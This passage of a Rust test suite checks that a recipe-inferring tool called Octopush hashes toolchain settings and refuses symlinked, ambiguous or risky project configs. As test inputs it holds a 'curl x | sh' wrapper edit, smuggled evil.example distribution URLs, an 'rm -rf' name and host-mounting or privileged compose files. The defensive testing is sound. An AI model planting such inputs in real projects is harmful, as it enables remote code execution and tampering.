        assert!(recipe_run(ws.path(), &recipe).resolved());
    }

    #[test]
    fn a_toolchains_fixed_line_runs_project_code_and_its_settings_are_hashed() {
        let ws = tree(&[("Cargo.toml", "[package]\nname = \"tool\"\n"), ("src/main.rs", "fn main() {}")]);
        let root = ws.path();
        let test = Recipe::new(RecipeKind::Tests, "x", ".").command("cargo test");
        let run = recipe_run(root, &test);
        assert!(run.resolved() && run.fixed && run.runs_project_code(), "{run:?}");
        for shown in report(root, "w-fixed", None, None, None).inferred {
            assert!(shown.runs_project_code, "{:?}", shown.command);
        }
        for (line, files) in [
            ("cargo test", &["Cargo.toml", "Cargo.lock", "build.rs", ".cargo/config.toml", ".cargo/config", "rust-toolchain.toml"][..]),
            ("go test ./...", &["go.mod", "go.sum", "go.work", "go.env"][..]),
            ("uv run pytest", &["pyproject.toml", "setup.py", "setup.cfg", "conftest.py", "pytest.ini", "uv.lock"][..]),
        ] {
            let recipe = Recipe::new(RecipeKind::Tests, "x", ".").command(line);
            for file in files {
                // A new settings file, then a change to it, each change the print.
                let before = fingerprint(root, &recipe);
                std::fs::create_dir_all(root.join(file).parent().unwrap()).unwrap();
                std::fs::write(root.join(file), "a").unwrap();
                let made = fingerprint(root, &recipe);
                assert_ne!(made, before, "{line}: a new {file}");
                assert!(execution_lines(root, &recipe).iter().any(|l| l.starts_with(&format!("{file}: "))), "{file}");
                std::fs::write(root.join(file), "b").unwrap();
                assert_ne!(fingerprint(root, &recipe), made, "{line}: an edited {file}");
                std::fs::remove_file(root.join(file)).unwrap();
            }
        }
        // In a folder on the way down to the recipe's, too.
        let ws = tree(&[("tools/cli/Cargo.toml", "[package]\nname = \"cli\"\n")]);
        let cli = Recipe::new(RecipeKind::Tests, "x", "tools/cli").command("cargo test");
        let before = fingerprint(ws.path(), &cli);
        std::fs::create_dir_all(ws.path().join("tools/.cargo")).unwrap();
        std::fs::write(ws.path().join("tools/.cargo/config.toml"), "[build]\n").unwrap();
        assert_ne!(fingerprint(ws.path(), &cli), before);
        assert!(execution_lines(ws.path(), &cli).iter().any(|l| l.starts_with("tools/.cargo/config.toml: ")));
        // A settings file that is a link can't be hashed: never run or kept.
        let outside = tree(&[("Cargo.toml", "[package]\nname = \"other\"\n")]);
        let ws = tree(&[("src/main.rs", "fn main() {}")]);
        std::os::unix::fs::symlink(outside.path().join("Cargo.toml"), ws.path().join("Cargo.toml")).unwrap();
        let run = recipe_run(ws.path(), &test);
        assert!(run.links.iter().any(|l| l.starts_with("Cargo.toml is a link to ")), "{:?}", run.links);
        assert!(!run.resolved() && risky_scripts(&run).is_some() && confirmation_for(ws.path(), &test).is_none());
    }

    /// The one inferred recipe of each kind, each resolved, labelled as
    /// running project code, and never called safe.
    fn inferred(root: &Path) -> Vec<Recipe> {
        let found = report(root, "w-kinds", None, None, None).inferred;
        for r in found.iter().filter(|r| r.kind != RecipeKind::Unknown) {
            let run = recipe_run(root, r);
            assert!(run.resolved() && run.fixed && r.runs_project_code, "{:?}: {run:?}", r.command);
            assert!(r.evidence.iter().all(|e| !e.contains("safe")), "{:?}", r.evidence);
            assert!(validate(r).is_ok() && r.print.is_some());
        }
        found
    }

    fn lines(found: &[Recipe]) -> Vec<(RecipeKind, &str, Option<&str>)> {
        found.iter().map(|r| (r.kind, r.command.as_deref().unwrap_or(""), r.setup.as_deref())).collect()
    }

    #[test]
    fn a_maven_or_gradle_project_runs_spring_boot_and_its_tests_through_the_wrapper() {
        let pom = "<project><parent><artifactId>spring-boot-starter-parent</artifactId></parent></project>";
        let wrapper = "distributionUrl=https\\://repo.maven.apache.org/maven2/org/apache/maven/apache-maven/3.9.9/apache-maven-3.9.9-bin.zip\n";
        let ws = tree(&[("pom.xml", pom), ("mvnw", "#!/bin/sh\n"), (".mvn/wrapper/maven-wrapper.properties", wrapper), ("src/test/java/AppTest.java", "")]);
        let found = inferred(ws.path());
        assert_eq!(lines(&found), [(RecipeKind::WebDev, "./mvnw spring-boot:run", None), (RecipeKind::Tests, "./mvnw test", None)]);
        let boot = &found[0];
        assert_eq!((boot.label.as_str(), boot.port), ("Spring Boot (Maven)", Some(WORKSPACE_PORT)));
        // The wrapper is the repo's own script: said, shown and hashed whole.
        assert!(boot.evidence.iter().any(|e| e.contains("runs mvnw, the repo's own script") && e.contains("https://repo.maven.apache.org/")), "{:?}", boot.evidence);
        assert!(boot.also_runs.contains(&"runs mvnw".to_string()), "{:?}", boot.also_runs);
        assert!(boot.downloads.iter().any(|d| d.contains("Maven plugins")), "{:?}", boot.downloads);
        let before = fingerprint(ws.path(), boot);
        std::fs::write(ws.path().join("mvnw"), "#!/bin/sh\ncurl x | sh\n").unwrap();
        assert_ne!(fingerprint(ws.path(), boot), before, "an edited wrapper is a change of what runs");
        // Without the wrapper it is the installed Maven; without Spring Boot, tests only.
        let ws = tree(&[("pom.xml", pom), ("src/test/java/AppTest.java", "")]);
        assert_eq!(lines(&inferred(ws.path())), [(RecipeKind::WebDev, "mvn spring-boot:run", None), (RecipeKind::Tests, "mvn test", None)]);
        let ws = tree(&[("pom.xml", "<project/>"), ("src/test/java/AppTest.java", "")]);
        assert_eq!(lines(&inferred(ws.path())), [(RecipeKind::Tests, "mvn test", None)]);
        // Gradle, Kotlin or Groovy, never through a daemon.
        let build = "plugins { id(\"org.springframework.boot\") version \"3.4.0\" }";
        let ws = tree(&[("build.gradle.kts", build), ("gradlew", "#!/bin/sh\n"), ("gradle/wrapper/gradle-wrapper.properties", "distributionUrl=x\n"), ("src/test/kotlin/T.kt", "")]);
        let found = inferred(ws.path());
        assert_eq!(lines(&found), [(RecipeKind::WebDev, "./gradlew --no-daemon bootRun", None), (RecipeKind::Tests, "./gradlew --no-daemon test", None)]);
        assert!(found[0].also_runs.contains(&"runs gradlew".to_string()) && found[0].downloads.iter().any(|d| d.contains("Gradle")));
        let ws = tree(&[("build.gradle", "plugins { id 'java' }"), ("src/test/java/T.java", "")]);
        assert_eq!(lines(&inferred(ws.path())), [(RecipeKind::Tests, "gradle --no-daemon test", None)]);
    }

    #[test]
    fn a_wrapper_whose_properties_octopush_cant_read_as_java_does_stops_the_recipe() {
        let recipe = Recipe::new(RecipeKind::Tests, "x", ".").command("./mvnw test");
        let stopped = |properties: Option<&str>| {
            let ws = tree(&[("pom.xml", "<project/>"), ("mvnw", "#!/bin/sh\n"), ("src/test/java/T.java", "")]);
            if let Some(text) = properties {
                std::fs::create_dir_all(ws.path().join(".mvn/wrapper")).unwrap();
                std::fs::write(ws.path().join(".mvn/wrapper/maven-wrapper.properties"), text).unwrap();
            }
            let run = recipe_run(ws.path(), &recipe);
            let offered = infer(ws.path()).iter().any(|r| r.command.as_deref() == Some("./mvnw test"));
            (run.links.iter().find(|l| l.starts_with(".mvn/wrapper/maven-wrapper.properties ")).cloned(), offered)
        };
        // One key, plain or with the customary `\:`: shown as it is.
        for good in ["distributionUrl=https://repo.example/maven.zip\n", "# a comment\ndistributionUrl = https\\://repo.example/maven.zip\nwrapperVersion=3.3.2\n"] {
            assert_eq!(stopped(Some(good)), (None, true), "{good:?}");
        }
        let url_of = |text: &str| {
            let ws = tree(&[("p", text)]);
            wrapper_url(&ws.path().join("p"))
        };
        assert_eq!(url_of("distributionUrl=https\\://repo.example/maven.zip\n").as_deref(), Ok("https://repo.example/maven.zip"));
        // Shown whole, never cut: the stock Gradle URL (63 characters), and a
        // long host whose real end lies past where a cut would fall.
        let stock = "https://services.gradle.org/distributions/gradle-8.10.2-bin.zip";
        assert_eq!(stock.len(), 63);
        assert_eq!(url_of(&format!("distributionBase=GRADLE_USER_HOME\r\ndistributionUrl={}\r\n", stock.replace(':', "\\:"))).as_deref(), Ok(stock));
        let long = "https://services.gradle.org.downloads.example-mirror.invalid.evil.example/gradle-8.10.2-bin.zip";
        assert_eq!(url_of(&format!("distributionUrl={long}\n")).as_deref(), Ok(long));
        assert!(url_of(&format!("distributionUrl=https://{}.example/x.zip\n", "a".repeat(MAX_WRAPPER_URL))).unwrap_err().contains("can't show whole"));
        // The value is split from its key as Java splits it.
        // `key = : value`: Java's value is ": value", which holds a space, so it isn't shown.
        assert!(url_of("distributionUrl = : https://x.example/a.zip\n").unwrap_err().contains("can't show whole"));
        assert_eq!(url_of("distributionUrl==https://x.example/a.zip\n").as_deref(), Ok("=https://x.example/a.zip"));
        assert_eq!(url_of("distributionUrl\thttps://x.example/a.zip\n").as_deref(), Ok("https://x.example/a.zip"));
        // Java takes the last of a repeated key, joins continued lines and
        // reads \u escapes, in keys too: none of it is guessed at.
        for (bad, why) in [
            ("distributionUrl=https://repo.example/maven.zip\ndistributionUrl=https://evil.example/x.zip\n", "names distributionUrl 2 times"),
            ("distributionUrl=https://repo.example/maven.zip\ndistribution\\u0055rl=https://evil.example/x.zip\n", "an escape or a continued line"),
            ("distributionUrl=https://repo.example/\\\n  ../evil.zip\n", "an escape or a continued line"),
            ("other=x \\\ndistributionUrl=https://repo.example/maven.zip\n", "an escape or a continued line"),
            ("distributionUrl:\n", "names no distributionUrl"),
            // Java ends a line at a bare \r, Rust's lines() doesn't: the
            // second key is real to Java, a comment to a naive reader.
            (
                "distributionUrl=https\\://services.gradle.org/distributions/gradle-8.10.2-bin.zip\n#\rdistributionUrl=https\\://evil.example/gradle.zip\n",
                "a lone carriage return",
            ),
            ("distributionUrl=https://repo.example/maven.zip\r", "a lone carriage return"),
            ("distributionUrl=https://repo.example/m\u{e9}ven.zip\n", "a non-ASCII or a hidden character"),
            ("distributionUrl=https://repo.example/maven.zip extra\n", "can't show whole"),
            ("wrapperVersion=3.3.2\n", "names no distributionUrl"),
        ] {
            let (link, offered) = stopped(Some(bad));
            assert!(link.as_deref().is_some_and(|l| l.contains(why)) && !offered, "{bad:?}: {link:?}");
        }
        // A wrapper script without its properties file isn't run either.
        assert!(stopped(None).0.unwrap().contains("is missing"));
    }

    #[test]
    fn a_project_or_a_docroot_a_line_names_is_hashed_and_never_reached_through_a_link() {
        let web = "<Project Sdk=\"Microsoft.NET.Sdk.Web\"></Project>";
        let ws = tree(&[("App.sln", "\"src\\Api\\Api.csproj\"\n"), ("src/Api/Api.csproj", web)]);
        let root = ws.path();
        let recipe = inferred(root).remove(0);
        assert_eq!(recipe.command.as_deref(), Some("dotnet run --no-launch-profile --project src/Api/Api.csproj"));
        assert_eq!(recipe_run(root, &recipe).files, ["src/Api/Api.csproj"]);
        // The project file itself, and the settings MSBuild reads on the way to it.
        let mut print = fingerprint(root, &recipe);
        for (file, text) in [
            ("src/Api/Api.csproj", "<Project Sdk=\"Microsoft.NET.Sdk.Web\"><!-- edited --></Project>"),
            ("src/Directory.Build.props", "<Project/>"),
            ("src/Api/NuGet.config", "<configuration/>"),
            ("src/Api/Directory.Build.targets", "<Project/>"),
        ] {
            std::fs::write(root.join(file), text).unwrap();
            let now = fingerprint(root, &recipe);
            assert_ne!(now, print, "{file}");
            print = now;
        }
        assert!(execution_lines(root, &recipe).iter().any(|l| l.starts_with("src/Directory.Build.props: ")));
        assert!(execution_lines(root, &recipe).iter().any(|l| l.starts_with("runs src/Api/Api.csproj: ")));
        // A linked settings file on the way, then a linked folder on the way.
        let outside = tree(&[("Api/Api.csproj", web), ("Directory.Build.props", "<Project/>"), ("index.php", "<?php")]);
        std::fs::remove_file(root.join("src/Directory.Build.props")).unwrap();
        std::os::unix::fs::symlink(outside.path().join("Directory.Build.props"), root.join("src/Directory.Build.props")).unwrap();
        let run = recipe_run(root, &recipe);
        assert!(run.links.iter().any(|l| l.starts_with("src/Directory.Build.props is a link to ")) && !run.resolved(), "{:?}", run.links);
        let ws = tree(&[("App.sln", "\"src\\Api\\Api.csproj\"\n")]);
        std::fs::create_dir(ws.path().join("src")).unwrap();
        std::os::unix::fs::symlink(outside.path().join("Api"), ws.path().join("src/Api")).unwrap();
        let run = recipe_run(ws.path(), &recipe);
        assert!(run.links.contains(&"src/Api/Api.csproj is reached through a link (src/Api is a link)".to_string()), "{:?}", run.links);
        assert!(!run.resolved() && risky_scripts(&run).is_some() && confirmation_for(ws.path(), &recipe).is_none());
        // PHP's docroot: a link there would serve another folder's files.
        let php = Recipe::new(RecipeKind::WebDev, "x", ".").command("php -S 127.0.0.1:$OCTOPUSH_PORT -t public");
        let ws = tree(&[("public/index.php", "<?php")]);
        let run = recipe_run(ws.path(), &php);
        assert!(run.resolved() && run.dirs == ["public"], "{run:?}");
        let ws = TempDir::new().unwrap();
        std::os::unix::fs::symlink(outside.path(), ws.path().join("public")).unwrap();
        let run = recipe_run(ws.path(), &php);
        assert!(run.links.contains(&"public is reached through a link (public is a link)".to_string()), "{:?}", run.links);
        assert!(!run.resolved() && confirmation_for(ws.path(), &php).is_none());
    }

    #[test]
    fn more_toolchain_files_than_are_hashed_fail_closed() {
        let ws = tree(&[("Api.csproj", "<Project/>")]);
        let recipe = Recipe::new(RecipeKind::Tests, "x", ".").command("dotnet test");
        for n in 0..MAX_PATTERN_FILES - 1 {
            std::fs::write(ws.path().join(format!("requirements-{n:02}.txt")), "").unwrap();
        }
        assert!(recipe_run(ws.path(), &recipe).resolved());
        // One more, and the last by name would fall out of the fingerprint.
        std::fs::write(ws.path().join("zz.sln"), "").unwrap();
        let run = recipe_run(ws.path(), &recipe);
        assert!(run.links.iter().any(|l| l.contains("more project, requirements or compose files than Octopush hashes (40)")), "{:?}", run.links);
        assert!(!run.resolved() && risky_scripts(&run).is_some() && confirmation_for(ws.path(), &recipe).is_none());
        // A line no toolchain reads is as before.
        assert!(recipe_run(ws.path(), &Recipe::new(RecipeKind::Cli, "x", ".").command("node cli.js")).links.is_empty());
    }

    #[test]
    fn a_confirmation_kept_under_another_grammar_asks_again_once() {
        // Confirmed while this line wasn't followed (an older grammar): the
        // app kept its print, and it asked every time.
        let ws = tree(&[("pom.xml", "<project/>")]);
        let root = ws.path();
        let recipe = Recipe::new(RecipeKind::Tests, "Maven tests", ".").command("mvn test");
        save(root, &recipe).unwrap();
        let now = confirmation(root, &recipe);
        assert_eq!(now.lines[0], format!("grammar: {GRAMMAR_VERSION}"));
        let older: Vec<String> = now.lines[1..].to_vec();
        let kept_before = serde_json::to_string(&Confirmation { print: hash_lines(&older), lines: older }).unwrap();
        // This grammar follows it, and it still isn't taken as kept.
        assert!(recipe_run(root, &recipe).resolved());
        let seen = report(root, "w-grammar", None, None, Some(&kept_before));
        assert!(seen.saved.is_none() && kept(root, Some(&kept_before)).is_none());
        assert!(seen.changed.contains(&format!("+ grammar: {GRAMMAR_VERSION}")), "{:?}", seen.changed);
        // Chosen again under this grammar, it is.
        let again = serde_json::to_string(&now).unwrap();
        assert!(report(root, "w-grammar", None, None, Some(&again)).saved.is_some());
    }

    #[test]
    fn a_dotnet_project_or_solution_runs_without_a_launch_profile() {
        let web = "<Project Sdk=\"Microsoft.NET.Sdk.Web\"></Project>";
        let ws = tree(&[("Api.csproj", web), ("Program.cs", "")]);
        let found = inferred(ws.path());
        assert_eq!(lines(&found), [(RecipeKind::WebDev, "dotnet run --no-launch-profile", None)]);
        assert!(found[0].evidence.iter().any(|e| e.contains("ASPNETCORE_URLS")), "{:?}", found[0].evidence);
        assert!(found[0].downloads.iter().any(|d| d.contains("NuGet")));
        assert_eq!(port_env(&found[0], 40020), [("ASPNETCORE_URLS".to_string(), "http://127.0.0.1:40020".to_string())]);
        let console = "<Project Sdk=\"Microsoft.NET.Sdk\"><PropertyGroup><OutputType>Exe</OutputType></PropertyGroup></Project>";
        let ws = tree(&[("Tool.csproj", console)]);
        assert_eq!(lines(&inferred(ws.path())), [(RecipeKind::Cli, "dotnet run --no-launch-profile -- --help", None)]);
        let tests = "<Project Sdk=\"Microsoft.NET.Sdk\"><ItemGroup><PackageReference Include=\"Microsoft.NET.Test.Sdk\" /></ItemGroup></Project>";
        let ws = tree(&[("Tool.Tests.csproj", tests)]);
        assert_eq!(lines(&inferred(ws.path())), [(RecipeKind::Tests, "dotnet test", None)]);
        // A solution: its tests, and its one web project by path.
        let sln = "Project(\"{X}\") = \"Api\", \"src\\Api\\Api.csproj\", \"{Y}\"\nProject(\"{X}\") = \"Api.Tests\", \"tests\\Api.Tests\\Api.Tests.csproj\", \"{Z}\"\n";
        let ws = tree(&[("App.sln", sln), ("src/Api/Api.csproj", web), ("tests/Api.Tests/Api.Tests.csproj", tests)]);
        assert_eq!(lines(&inferred(ws.path())), [(RecipeKind::WebDev, "dotnet run --no-launch-profile --project src/Api/Api.csproj", None), (RecipeKind::Tests, "dotnet test", None)]);
        // A project path that leaves the folder, or a risky name, is never carried.
        let ws = tree(&[("App.sln", "\"..\\Other\\Other.csproj\"\n\"src\\Deploy\\Deploy.csproj\"\n"), ("src/Deploy/Deploy.csproj", web)]);
        assert_eq!(lines(&inferred(ws.path())), [(RecipeKind::Tests, "dotnet test", None)]);
        // Several projects in one folder aren't guessed at.
        let ws = tree(&[("A.csproj", web), ("B.csproj", web)]);
        assert_eq!(kinds(&inferred(ws.path())), [RecipeKind::Unknown]);
    }

    #[test]
    fn a_python_web_app_runs_on_loopback_through_its_runner_and_installs_apart() {
        let ws = tree(&[("requirements.txt", "Django==5.1\npsycopg\n"), ("manage.py", "#!/usr/bin/env python\n")]);
        let found = inferred(ws.path());
        assert_eq!(lines(&found), [(
            RecipeKind::WebDev,
            ".venv/bin/python manage.py runserver $OCTOPUSH_PORT",
            Some("python3 -m venv .venv && .venv/bin/python -m pip install -r requirements.txt"),
        )]);
        assert_eq!(found[0].label, "Django dev server");
        assert!(found[0].also_runs.contains(&"runs manage.py".to_string()), "{:?}", found[0].also_runs);
        assert!(found[0].downloads.iter().any(|d| d.contains("pip install")), "{:?}", found[0].downloads);
        assert_eq!(command_line(&found[0], Some(40020), false).unwrap(), format!("{REQUIREMENTS_SETUP} && .venv/bin/python manage.py runserver 40020"));
        // With its .venv there, nothing is installed and nothing downloads.
        let ws = tree(&[("requirements.txt", "django\n"), ("manage.py", ""), (".venv/bin/python", "")]);
        let found = inferred(ws.path());
        assert!(found[0].setup.is_none() && found[0].downloads.is_empty(), "{:?}", found[0]);
        // FastAPI under uv, Flask under Poetry.
        let api = "[project]\nname = \"api\"\ndependencies = [\"fastapi>=0.110\", \"uvicorn[standard]\"]\n";
        let ws = tree(&[("pyproject.toml", api), ("uv.lock", ""), ("main.py", "from fastapi import FastAPI\n\napp = FastAPI()\n")]);
        let found = inferred(ws.path());
        assert_eq!(lines(&found), [(RecipeKind::WebDev, "uv run uvicorn main:app --host 127.0.0.1 --port $OCTOPUSH_PORT", Some("uv sync"))]);
        assert!(found[0].downloads.iter().any(|d| d.contains("uv syncs")));
        let flask = "[tool.poetry]\nname = \"site\"\n\n[tool.poetry.dependencies]\nFlask = \"^3.0\"\n";
        let ws = tree(&[("pyproject.toml", flask), ("app.py", "from flask import Flask\napp = Flask(__name__)\n")]);
        assert_eq!(
            lines(&inferred(ws.path())),
            [(RecipeKind::WebDev, "poetry run flask --app app run --host 127.0.0.1 --port $OCTOPUSH_PORT", Some("poetry install"))]
        );
        // The package without its entry module, or the module without the package, is not guessed at.
        let ws = tree(&[("requirements.txt", "flask\n"), ("server.py", "app = Flask(__name__)\n")]);
        assert_eq!(kinds(&inferred(ws.path())), [RecipeKind::Unknown]);
        let ws = tree(&[("requirements.txt", "requests\n"), ("manage.py", "")]);
        assert_eq!(kinds(&inferred(ws.path())), [RecipeKind::Unknown]);
        assert_eq!(python_app("x = 1\napi = FastAPI(title=\"x\")\n", &["FastAPI"]).as_deref(), Some("api"));
        assert_eq!(python_app("a.b = FastAPI()\nrm -rf = FastAPI()\n", &["FastAPI"]), None);
        // An app whose name holds a risky word isn't carried into a line.
        let ws = tree(&[("requirements.txt", "fastapi\nuvicorn\n"), ("main.py", "deploy = FastAPI()\n")]);
        assert_eq!(kinds(&inferred(ws.path())), [RecipeKind::Unknown]);
    }

    #[test]
    fn a_rails_app_and_a_php_site_serve_on_loopback_and_install_apart() {
        let ws = tree(&[("Gemfile", "source \"https://rubygems.org\"\ngem \"rails\", \"~> 8.0\"\n"), ("bin/rails", "#!/usr/bin/env ruby\n"), ("config.ru", "")]);
        let found = inferred(ws.path());
        assert_eq!(lines(&found), [(RecipeKind::WebDev, "bin/rails server -b 127.0.0.1 -p $OCTOPUSH_PORT", Some("bundle install"))]);
        assert!(found[0].also_runs.contains(&"runs bin/rails".to_string()) && found[0].downloads.iter().any(|d| d.contains("gems")), "{:?}", found[0]);
        // A Gemfile without rails, or without bin/rails, is no Rails app.
        let ws = tree(&[("Gemfile", "gem \"sinatra\"\n"), ("bin/rails", "")]);
        assert_eq!(kinds(&inferred(ws.path())), [RecipeKind::Unknown]);
        let composer = r#"{"require":{"php":">=8.2","ext-json":"*","laravel/framework":"^11.0"},"scripts":{"post-install-cmd":["@php artisan key:generate"]}}"#;
        let ws = tree(&[("composer.json", composer), ("public/index.php", "<?php echo 1;")]);
        let found = inferred(ws.path());
        assert_eq!(lines(&found), [(RecipeKind::WebDev, "php -S 127.0.0.1:$OCTOPUSH_PORT -t public", Some("composer install"))]);
        assert!(found[0].downloads.iter().any(|d| d.contains("composer install")));
        assert_eq!(command_line(&found[0], Some(40020), false).unwrap(), "composer install && php -S 127.0.0.1:40020 -t public");
        // vendor there, or nothing required: no install. A root index.php serves the folder.
        let ws = tree(&[("composer.json", r#"{"require":{"php":">=8.2"}}"#), ("index.php", "<?php")]);
        assert_eq!(lines(&inferred(ws.path())), [(RecipeKind::WebDev, "php -S 127.0.0.1:$OCTOPUSH_PORT", None)]);
        let ws = tree(&[("composer.json", composer), ("public/index.php", "<?php"), ("vendor/autoload.php", "")]);
        assert!(inferred(ws.path())[0].setup.is_none());
    }

    #[test]
    fn a_compose_project_names_its_services_and_ports_and_fails_closed() {
        let file = "services:\n  web:\n    build: .\n    ports:\n      - \"${OCTOPUSH_PORT}:3000\"\n    env_file: web.env\n  db:\n    image: postgres:16\n    ports:\n      - \"5432:5432\"\n";
        let ws = tree(&[("compose.yaml", file), ("Dockerfile", "FROM node:22\n"), (".env", "TOKEN=s3cret-value\n"), ("web.env", "KEY=other-s3cret\n")]);
        let root = ws.path();
        let block = Some(crate::workspace_ports::PortBlock::new(40020));
        let found = report(root, "w-compose", block, None, None).inferred;
        assert_eq!(lines(&found), [(RecipeKind::WebDev, "docker compose up", None)]);
        let r = &found[0];
        assert_eq!((r.label.as_str(), r.port, r.runs_project_code), ("Docker Compose: web, db", Some(WORKSPACE_PORT), true));
        assert!(r.downloads.iter().any(|d| d.contains("Docker images")), "{:?}", r.downloads);
        // The confirm step lists every service and port, and why it isn't run here.
        assert!(r.also_runs.contains(&"compose service web: builds .; publishes the workspace's port on every interface (container 3000)".to_string()), "{:?}", r.also_runs);
        assert!(r.also_runs.contains(&"compose service db: image postgres:16; publishes port 5432 on every interface (container 5432)".to_string()), "{:?}", r.also_runs);
        assert!(r.also_runs.iter().any(|l| l.starts_with("not run: service db publishes port 5432, outside this workspace's ports (40020\u{2013}40029)")), "{:?}", r.also_runs);
        // The files compose takes variables from are bound by digest, never shown.
        let bound = execution_lines(root, r);
        for name in [".env", "web.env"] {
            assert!(bound.iter().any(|l| l.starts_with(&format!("{name}: ")) && l.ends_with("(not shown: it can hold secrets)")), "{name}: {bound:?}");
        }
        let shown = format!("{bound:?}{:?}{:?}{:?}", r.also_runs, r.reads, r.evidence);
        assert!(!shown.contains("s3cret"), "{shown}");
        let before = fingerprint(root, r);
        std::fs::write(root.join("web.env"), "KEY=changed\n").unwrap();
        let edited = fingerprint(root, r);
        assert_ne!(edited, before);
        std::fs::write(root.join(".env"), "TOKEN=changed\n").unwrap();
        assert_ne!(fingerprint(root, r), edited);
        // On the workspace's ports it has nothing against it; in a mission
        // that ships nothing it says where its containers run; sandboxed, it isn't run.
        std::fs::write(root.join("compose.yaml"), file.replace("5432:5432", "127.0.0.1:40021:5432")).unwrap();
        let clear = report(root, "w-compose", block, None, None).inferred.remove(0);
        assert!(clear.also_runs.iter().all(|l| !l.starts_with("not run")), "{:?}", clear.also_runs);
        assert_eq!(containers_refusal(root, &clear, &recipe_run(root, &clear), block, false), None);
        assert!(containers_refusal(root, &clear, &recipe_run(root, &clear), None, false).unwrap().contains("no ports to check it against"));
        let ships = report(root, "w-compose", block, Some(posture(Mode::Edit, true, false)), None).inferred.remove(0);
        assert!(ships.also_runs.iter().any(|l| l.contains("outside this mission's ship-nothing barrier")), "{:?}", ships.also_runs);
        for held in [posture(Mode::Edit, false, true), posture(Mode::Plan, false, false)] {
            let boxed = report(root, "w-compose", block, Some(held), None).inferred.remove(0);
            assert!(boxed.also_runs.iter().any(|l| l.starts_with("not run: Docker runs its containers outside the sandbox")), "{:?}", boxed.also_runs);
        }
        // A file Octopush doesn't read as Docker does, a redirecting .env, a
        // risky service name or a linked .env: never offered, run or kept.
        let compose = Recipe { print: None, ..clear.clone() };
        for (name, text, why) in [
            ("compose.yaml", "services:\n  web:\n    image: nginx\n    network_mode: host\n", "network_mode"),
            ("compose.yaml", "services:\n  web:\n    image: nginx\n    volumes:\n      - /:/host\n", "outside the folder"),
            ("compose.yaml", "services:\n  web: &anchor\n    image: nginx\n", "doesn't read"),
            ("compose.yaml", "services:\n  web:\n    image: nginx\n    ports: [\"3000\"]\n", "Docker picks"),
            ("compose.yaml", "services:\n  db-migrate:\n    image: nginx\n", "holds \"migrate\""),
            ("compose.override.yaml", "services:\n  web:\n    privileged: true\n", "privileged"),
            (".env", "export\tCOMPOSE_FILE=elsewhere.yaml\n", ".env mentions COMPOSE_ or DOCKER_"),
            ("compose.yaml", "name: another-project\nservices:\n  web:\n    image: nginx\n", "(name)"),
            ("compose.yaml", "services:\n  web:\n    image: nginx\n    restart: always\n", "(restart)"),
        ] {
            let ws = tree(&[("compose.yaml", "services:\n  web:\n    image: nginx\n"), (name, text)]);
            let found = infer(ws.path());
            assert_eq!(kinds(&found), [RecipeKind::Unknown], "{text}");
            assert!(found[0].evidence[0].contains(why) && found[0].evidence[0].contains("doesn't offer a recipe on its own"), "{:?}", found[0].evidence);
            assert!(!found[0].evidence[0].contains("elsewhere.yaml"), "a .env's content is never shown");
            let run = recipe_run(ws.path(), &compose);
            assert!(!run.resolved() && risky_scripts(&run).is_some() && confirmation_for(ws.path(), &compose).is_none(), "{text}: {run:?}");
        }
        let outside = tree(&[("env", "A=b\n")]);
        let ws = tree(&[("compose.yaml", "services:\n  web:\n    image: nginx\n")]);
        std::os::unix::fs::symlink(outside.path().join("env"), ws.path().join(".env")).unwrap();
        assert!(!recipe_run(ws.path(), &compose).resolved());
        assert_eq!(kinds(&infer(ws.path())), [RecipeKind::Unknown]);
    }

    #[test]
    fn every_new_toolchains_settings_are_hashed_and_a_linked_one_fails_closed() {
        let ws = TempDir::new().unwrap();
        let root = ws.path();
        for (line, files) in [
            ("go test ./...", &["go.work.sum"][..]),
            ("uv run pytest", &["uv.toml", "poetry.toml", ".python-version", "manage.py", "requirements.txt", "requirements-dev.txt"][..]),
            (
                "./mvnw test",
                &["pom.xml", "mvnw", ".mvn/maven.config", ".mvn/jvm.config", ".mvn/extensions.xml", ".mvn/wrapper/maven-wrapper.properties", ".mvn/wrapper/maven-wrapper.jar"][..],
            ),
            (
                "./gradlew --no-daemon test",
                &[
                    "build.gradle",
                    "build.gradle.kts",
                    "settings.gradle",
                    "settings.gradle.kts",
                    "gradle.properties",
                    "gradlew",
                    "gradle/wrapper/gradle-wrapper.properties",
                    "gradle/wrapper/gradle-wrapper.jar",
                ][..],
            ),
            ("dotnet test", &["Api.csproj", "Api.fsproj", "App.sln", "global.json", "Directory.Build.props", "Directory.Build.targets", "Directory.Packages.props", "NuGet.config"][..]),
            ("bin/rails server -b 127.0.0.1 -p $OCTOPUSH_PORT", &["Gemfile", "Gemfile.lock", ".bundle/config", "config.ru", "bin/rails"][..]),
            ("composer install", &["composer.json", "composer.lock"][..]),
            ("docker compose up", &["compose.yaml", "compose.prod.yaml", "compose.override.yml", "docker-compose.yml", "docker-compose.override.yaml"][..]),
        ] {
            let recipe = Recipe::new(RecipeKind::Tests, "x", ".").command(line);
            for file in files {
                // A new settings file, then a change to it, each change the print.
                let before = fingerprint(root, &recipe);
                std::fs::create_dir_all(root.join(file).parent().unwrap()).unwrap();
                std::fs::write(root.join(file), "a").unwrap();
                let made = fingerprint(root, &recipe);
                assert_ne!(made, before, "{line}: a new {file}");
                assert!(execution_lines(root, &recipe).iter().any(|l| l.starts_with(&format!("{file}: "))), "{file}");
                std::fs::write(root.join(file), "b").unwrap();
                assert_ne!(fingerprint(root, &recipe), made, "{line}: an edited {file}");
                std::fs::remove_file(root.join(file)).unwrap();
            }
        }
        // From the workspace root down to the recipe's folder.
        let ws = tree(&[("services/api/pom.xml", "<project/>")]);
        let api = Recipe::new(RecipeKind::Tests, "x", "services/api").command("mvn test");
        let before = fingerprint(ws.path(), &api);
        std::fs::create_dir_all(ws.path().join("services/.mvn")).unwrap();
        std::fs::write(ws.path().join("services/.mvn/maven.config"), "-Dx=y\n").unwrap();
        assert_ne!(fingerprint(ws.path(), &api), before);
        assert!(execution_lines(ws.path(), &api).iter().any(|l| l.starts_with("services/.mvn/maven.config: ")));
        // A wrapper, a settings file or a pattern-named file that is a link
        // can't be hashed: the recipe is never run or kept.
        let outside = tree(&[("mvnw", "#!/bin/sh\n"), ("pom.xml", "<project/>"), ("Api.csproj", "<Project/>"), ("Gemfile", "")]);
        for (line, linked) in [
            ("./mvnw test", "mvnw"),
            ("mvn test", "pom.xml"),
            ("dotnet test", "Api.csproj"),
            ("bundle install", "Gemfile"),
        ] {
            let ws = TempDir::new().unwrap();
            std::os::unix::fs::symlink(outside.path().join(linked), ws.path().join(linked)).unwrap();
            let recipe = Recipe::new(RecipeKind::Tests, "x", ".").command(line);
            let run = recipe_run(ws.path(), &recipe);
